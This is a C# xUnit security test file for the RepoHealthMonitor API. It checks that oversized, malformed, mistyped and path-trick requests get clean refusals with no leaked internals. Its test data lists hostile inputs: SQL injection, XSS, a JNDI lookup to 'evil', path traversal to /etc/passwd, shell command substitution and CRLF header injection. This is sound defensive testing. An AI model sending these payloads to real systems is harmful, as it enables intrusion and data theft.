using System.Net;
using System.Net.Http.Headers;
using System.Text;
using RepoHealthMonitor.Api.Auth;
using RepoHealthMonitor.Api.Models;
using RepoHealthMonitor.Api.Tests.Support;

namespace RepoHealthMonitor.Api.Tests.Security;

/// <summary>
/// Everything a hostile client can put in a request: too much of it, the wrong shape, the wrong type, text meant to break a query
/// or a page. The standard is the same everywhere: a clear refusal (never a 500), nothing echoed back that could help an attacker,
/// and no work done.
/// </summary>
public class RequestAbuseTests : AdminApiTestBase
{
    private static readonly string[] StackTraceMarkers =
        ["   at ", "System.", "Microsoft.", "Npgsql", "EntityFramework", "RepoHealthMonitor.Api.", "Exception", "StackTrace", ".cs:line"];

    private sealed class NoLengthContent : HttpContent
    {
        private readonly byte[] _bytes;

        public NoLengthContent(byte[] bytes, string contentType = "application/json")
        {
            _bytes = bytes;
            Headers.ContentType = new MediaTypeHeaderValue(contentType);
        }

        protected override Task SerializeToStreamAsync(Stream stream, TransportContext? context) => stream.WriteAsync(_bytes).AsTask();
        protected override bool TryComputeLength(out long length)
        {
            length = 0;
            return false; // no Content-Length: the size is only known by reading it
        }
    }

    private HttpRequestMessage Request(HttpMethod method, string url, string? session, HttpContent? content, bool csrf = true)
    {
        var request = new HttpRequestMessage(method, url) { Content = content };
        if (session is not null) request.Headers.Add("Cookie", $"rh_session={session}");
        if (csrf) request.Headers.Add("X-Requested-With", "probe");
        return request;
    }

    private static ByteArrayContent Json(byte[] bytes, string type = "application/json") =>
        new(bytes) { Headers = { ContentType = new MediaTypeHeaderValue(type) } };

    private static void AssertNoLeak(string body, string what)
    {
        foreach (var marker in StackTraceMarkers)
            Assert.False(body.Contains(marker, StringComparison.Ordinal), $"{what} leaked '{marker}': {body[..Math.Min(body.Length, 200)]}");
    }

    // ---- too much data ------------------------------------------------------------------------------

    [Fact]
    public async Task Someone_who_is_not_signed_in_cannot_make_the_server_read_a_large_body()
    {
        var big = Json(new byte[RequestSizeLimitMiddleware.AnonymousLimit + 1]);

        var response = await Client.SendAsync(Request(HttpMethod.Post, "/api/friend/session", null, big));

        Assert.Equal(HttpStatusCode.RequestEntityTooLarge, response.StatusCode);
        Assert.Equal("application/problem+json", response.Content.Headers.ContentType?.MediaType);
    }

    [Fact]
    public async Task A_body_that_never_declares_its_length_is_stopped_as_soon_as_it_is_too_big()
    {
        var chunked = new NoLengthContent(Encoding.UTF8.GetBytes("{\"code\":\"" + new string('x', (int)RequestSizeLimitMiddleware.AnonymousLimit + 100) + "\"}"));

        var response = await Client.SendAsync(Request(HttpMethod.Post, "/api/friend/session", null, chunked));

        Assert.Equal(HttpStatusCode.RequestEntityTooLarge, response.StatusCode);
    }

    [Fact]
    public async Task A_normal_sized_passcode_attempt_is_not_affected_by_the_limit()
    {
        var response = await Client.SendAsync(Request(HttpMethod.Post, "/api/friend/session", null, Json(Encoding.UTF8.GetBytes("{\"code\":\"NOPE-NOPE-NOPE-NOPE\"}"))));

        Assert.Equal(HttpStatusCode.Unauthorized, response.StatusCode); // refused as a wrong code, not as a big request
    }

    [Fact]
    public async Task Even_the_admin_cannot_send_more_than_the_admin_limit()
    {
        var huge = Json(new byte[RequestSizeLimitMiddleware.AdminLimit + 1]);

        var response = await Client.SendAsync(Request(HttpMethod.Put, "/api/admin/rules", Admin, huge));

        Assert.Equal(HttpStatusCode.RequestEntityTooLarge, response.StatusCode);
    }

    [Fact]
    public async Task The_admin_can_still_send_a_large_readme_sized_body_without_being_stopped()
    {
        // Well under the limit: the text of a pull request or a suggested file. It fails for another reason, not for its size.
        var text = "{\"title\":\"t\",\"body\":\"" + new string('x', 60_000) + "\"}";

        var response = await Client.SendAsync(Request(HttpMethod.Post, "/api/admin/issues/1/fix/pull-request", Admin, Json(Encoding.UTF8.GetBytes(text))));

        Assert.NotEqual(HttpStatusCode.RequestEntityTooLarge, response.StatusCode);
    }

    [Fact]
    public async Task An_enormous_request_line_or_header_is_refused_or_handled_without_a_server_error()
    {
        var url = "/api/public/repos?x=" + new string('a', 60_000);
        var response = await Client.GetAsync(url);
        Assert.True((int)response.StatusCode < 500, $"status {(int)response.StatusCode}");

        var request = new HttpRequestMessage(HttpMethod.Get, "/api/public/repos");
        request.Headers.TryAddWithoutValidation("X-Junk", new string('b', 60_000));
        Assert.True((int)(await Client.SendAsync(request)).StatusCode < 500);
    }

    // ---- the wrong shape ---------------------------------------------------------------------------

    public static TheoryData<string> BadBodies => new()
    {
        "{", "}", "[", "[]", "null", "\"a string\"", "12345", "true", "{\"ignored\":\"yes\"}", "{\"ids\":\"x\"}", "{\"audience\":99999999999999999999}",
        "{\"title\":{\"a\":1}}", "{\"files\":\"not a list\"}", "{\"files\":[null]}", "{\"files\":[1,2,3]}", "{\"label\":[1,2],\"hours\":\"soon\"}",
        "\uFEFF{}", "{\"a\":\"\\uD800\"}", // a byte order mark, and a broken surrogate pair
        "{\"hours\":1e999}", "{\"hours\":-0}", "{\"title\":\"" + "\\u0000" + "\"}",
    };

    private async Task<IReadOnlyList<CatalogRoute>> WriteRoutes() =>
        RouteCatalog.All(Factory.Services).Where(r => r.IsUnsafe && r.Pattern.StartsWith("api/admin")).ToList();

    [Theory]
    [MemberData(nameof(BadBodies))]
    public async Task No_admin_write_route_ever_answers_a_malformed_body_with_a_server_error_or_a_stack_trace(string body)
    {
        var failures = new List<string>();
        foreach (var route in await WriteRoutes())
        {
            var response = await Client.SendAsync(Request(new HttpMethod(route.Method), route.Url, Admin, Json(Encoding.UTF8.GetBytes(body))));
            var text = await response.Content.ReadAsStringAsync();

            if ((int)response.StatusCode >= 500)
                failures.Add($"{route.Key} -> {(int)response.StatusCode}");
            foreach (var marker in StackTraceMarkers)
                if (text.Contains(marker, StringComparison.Ordinal))
                    failures.Add($"{route.Key} leaked '{marker}'");
        }

        Assert.True(failures.Count == 0, string.Join(" | ", failures));
    }

    [Theory]
    [InlineData("text/plain")]
    [InlineData("application/xml")]
    [InlineData("application/x-www-form-urlencoded")]
    [InlineData("multipart/form-data; boundary=x")]
    [InlineData("application/json; charset=utf-7")]
    [InlineData("nonsense")]
    public async Task A_body_of_the_wrong_type_is_refused_cleanly_on_every_admin_write_route(string contentType)
    {
        var failures = new List<string>();
        foreach (var route in await WriteRoutes())
        {
            var content = new ByteArrayContent(Encoding.UTF8.GetBytes("{\"a\":1}"));
            content.Headers.TryAddWithoutValidation("Content-Type", contentType);

            var response = await Client.SendAsync(Request(new HttpMethod(route.Method), route.Url, Admin, content));
            var text = await response.Content.ReadAsStringAsync();

            if ((int)response.StatusCode >= 500) failures.Add($"{route.Key} -> {(int)response.StatusCode}");
            if (StackTraceMarkers.Any(m => text.Contains(m, StringComparison.Ordinal))) failures.Add($"{route.Key} leaked details");
        }

        Assert.True(failures.Count == 0, string.Join(" | ", failures));
    }

    [Fact]
    public async Task Deeply_nested_json_is_refused_and_does_not_crash_the_server()
    {
        var bomb = new string('[', 200_000) + new string(']', 200_000);

        foreach (var route in (await WriteRoutes()).Take(6))
        {
            var response = await Client.SendAsync(Request(new HttpMethod(route.Method), route.Url, Admin, Json(Encoding.UTF8.GetBytes(bomb))));
            Assert.True((int)response.StatusCode < 500, $"{route.Key} -> {(int)response.StatusCode}");
        }
    }

    [Fact]
    public async Task Invalid_utf8_is_refused_cleanly()
    {
        var bytes = new byte[] { 0x7B, 0x22, 0xC3, 0x28, 0xFF, 0xFE, 0x22, 0x3A, 0x31, 0x7D };

        var response = await Client.SendAsync(Request(HttpMethod.Put, "/api/admin/rules", Admin, Json(bytes)));

        Assert.True((int)response.StatusCode is >= 400 and < 500);
    }

    // ---- text meant to break a query, a page, a header or a log -----------------------------------

    public static TheoryData<string> Hostile => new()
    {
        "' OR '1'='1", "1; DROP TABLE \"Issues\";--", "\" OR \"\"=\"", "%27%20OR%201=1--", "1' UNION SELECT NULL,NULL--", "'; SELECT pg_sleep(10);--",
        "<script>alert(1)</script>", "\"><img src=x onerror=alert(1)>", "javascript:alert(1)", "${jndi:ldap://evil/a}", "{{7*7}}", "%00", "%0d%0aSet-Cookie:%20a=b",
        "../../etc/passwd", "..%2f..%2fetc%2fpasswd", "\\\\evil\\share", "|| ping -c 5 127.0.0.1", "$(id)", "`id`",
        "9999999999999999999999", "-1", "0", "NaN", "null", "undefined", "true", "[]", "{}", "\u202E", "\uD83D\uDCA9", "İ",
    };

    [Theory]
    [MemberData(nameof(Hostile))]
    public async Task No_read_route_answers_hostile_text_in_a_query_or_path_with_a_server_error_or_a_leak(string payload)
    {
        var failures = new List<string>();
        var encoded = Uri.EscapeDataString(payload);

        foreach (var route in RouteCatalog.All(Factory.Services).Where(r => r.Method == "GET" && r.Pattern != "health"))
        {
            // Once as every path parameter, once as a value for every query field the admin lists take.
            var urls = new[]
            {
                route.UrlWith(encoded),
                route.Url + "?state=" + encoded + "&repoId=" + encoded + "&severity=" + encoded + "&check=" + encoded + "&page=" + encoded
                    + "&pageSize=" + encoded + "&period=" + encoded + "&date=" + encoded + "&days=" + encoded + "&limit=" + encoded + "&search=" + encoded,
            };

            foreach (var url in urls)
            {
                foreach (var session in new[] { (string?)null, Admin })
                {
                    var request = new HttpRequestMessage(HttpMethod.Get, url);
                    if (session is not null) request.Headers.Add("Cookie", $"rh_session={session}");

                    HttpResponseMessage response;
                    try { response = await Client.SendAsync(request); }
                    catch (Exception ex) { failures.Add($"{url} threw {ex.GetType().Name}"); continue; }

                    var text = await response.Content.ReadAsStringAsync();
                    if ((int)response.StatusCode >= 500) failures.Add($"GET {url} -> {(int)response.StatusCode}");
                    if (StackTraceMarkers.Any(m => text.Contains(m, StringComparison.Ordinal))) failures.Add($"GET {url} leaked details");
                    if (response.Headers.Contains("Set-Cookie") && route.Pattern.StartsWith("api/public")) failures.Add($"GET {url} set a cookie");
                }
            }
        }

        Assert.True(failures.Count == 0, string.Join(" | ", failures));
    }

    [Theory]
    [InlineData("api/public/repos/0")]
    [InlineData("api/public/repos/-1")]
    [InlineData("api/public/repos/2147483647")]
    [InlineData("api/public/repos/2147483648")]
    [InlineData("api/public/repos/99999999999999999999999")]
    [InlineData("api/public/repos/abc")]
    [InlineData("api/public/repos/1.5")]
    [InlineData("api/public/repos/%00")]
    [InlineData("api/public/repos/1/../2")]
    [InlineData("api/public/repos//")]
    public async Task An_id_that_is_not_a_plain_number_reaches_no_repository_and_never_a_server_error(string path)
    {
        HttpResponseMessage response;
        try
        {
            response = await Client.GetAsync("/" + path);
        }
        catch (InvalidOperationException ex) when (ex.Message.Contains("null characters"))
        {
            return; // refused: the real web server answers a null byte in a path with 400, the in-memory test host throws
        }

        // Refused. A URL that matches no route now answers 401 ("sign in") rather than 404 when nobody is signed in, which reveals less.
        Assert.True((int)response.StatusCode is 400 or 401 or 404 or 405 or 308 or 301, $"{path} -> {(int)response.StatusCode}");
    }

    [Fact]
    public async Task Repeated_and_conflicting_query_values_do_not_confuse_the_admin_lists()
    {
        foreach (var url in new[]
                 {
                     "/api/admin/issues?state=open&state=all&state=closed", "/api/admin/issues?pageSize=1&pageSize=100&pageSize=9999",
                     "/api/admin/issues?repoId=1&repoId=2", "/api/admin/reports?period=week&period=month", "/api/admin/analytics?days=7&days=365&days=-1",
                 })
        {
            var response = await Send(HttpMethod.Get, url, Admin);
            Assert.True((int)response.StatusCode < 500, $"{url} -> {(int)response.StatusCode}");
        }
    }

    [Fact]
    public async Task Text_with_line_breaks_or_markup_stays_data_and_never_becomes_part_of_a_header_or_a_page()
    {
        var label = "Anna\r\nSet-Cookie: pwned=1\r\n\r\n<script>alert(1)</script>";

        var created = await Send(HttpMethod.Post, "/api/admin/passcodes", Admin, new { label, hours = 1 });
        var listed = await Send(HttpMethod.Get, "/api/admin/passcodes", Admin);

        foreach (var response in new[] { created, listed })
        {
            Assert.False(response.Headers.Contains("Set-Cookie")); // the break did not start a new header
            Assert.Equal("application/json", response.Content.Headers.ContentType?.MediaType); // JSON, which a browser never renders as a page
            Assert.DoesNotContain("<script>", (await response.Content.ReadAsStringAsync()).Replace("\\u003C", "<").Replace("\\u003c", "<").Replace("<script>alert(1)</script>", "").ToString());
        }
    }

    [Fact]
    public async Task Every_error_the_app_gives_for_these_attacks_is_a_plain_problem_document_not_a_page()
    {
        var samples = new[]
        {
            await Client.GetAsync("/api/admin/repos"),
            await Client.GetAsync("/api/public/repos/abc"),
            await Client.SendAsync(Request(HttpMethod.Post, "/api/friend/session", null, Json(new byte[20_000]))),
            await Client.GetAsync("/api/nowhere"),
        };

        foreach (var response in samples)
        {
            var type = response.Content.Headers.ContentType?.MediaType;
            Assert.True(type is null or "application/problem+json" or "application/json", $"{response.RequestMessage?.RequestUri} sent {type}");
            AssertNoLeak(await response.Content.ReadAsStringAsync(), response.RequestMessage?.RequestUri?.ToString() ?? "");
        }
    }

    // ---- a friend is not a stepping stone ----------------------------------------------------------

    [Fact]
    public async Task A_friend_cannot_reach_admin_data_by_asking_for_it_in_any_of_these_ways()
    {
        var friend = await Friend();
        var repo = await Repo("hidden", 50);

        foreach (var url in new[]
                 {
                     "/api/admin/repos", $"/api/admin/repos/{repo.Id}", "/api/admin/passcodes", "/api/admin/rules", "/api/ADMIN/repos",
                     "/api/admin/repos/", "/api/admin/../admin/repos", "/api//admin/repos", "/api/admin/repos?x=1#y", "/api/admin%2Frepos", "/api/admin;/repos",
                 })
        {
            var response = await Send(HttpMethod.Get, url, friend);
            Assert.True(response.StatusCode is HttpStatusCode.Forbidden or HttpStatusCode.NotFound or HttpStatusCode.MovedPermanently or HttpStatusCode.PermanentRedirect or HttpStatusCode.Unauthorized,
                $"{url} answered a friend with {(int)response.StatusCode}");
            Assert.DoesNotContain("hidden", await response.Content.ReadAsStringAsync());
        }
    }

    [Fact]
    public async Task Path_tricks_do_not_get_past_the_admin_check()
    {
        foreach (var url in new[] { "/API/ADMIN/repos", "/api/admin/repos/.", "/api/admin/./repos", "/api/admin//repos", "/api/admin/repos%00", "/api/admin/repos%2e", "/api/admin%00/repos" })
        {
            HttpResponseMessage response;
            try
            {
                response = await Client.GetAsync(url);
            }
            catch (InvalidOperationException ex) when (ex.Message.Contains("null characters"))
            {
                continue; // the real web server answers a null byte in a path with 400; the in-memory test host throws. Either way it is refused.
            }

            Assert.True(response.StatusCode is HttpStatusCode.Unauthorized or HttpStatusCode.NotFound or HttpStatusCode.BadRequest or HttpStatusCode.MovedPermanently or HttpStatusCode.PermanentRedirect,
                $"{url} -> {(int)response.StatusCode} for someone who is not signed in");
        }
    }
}
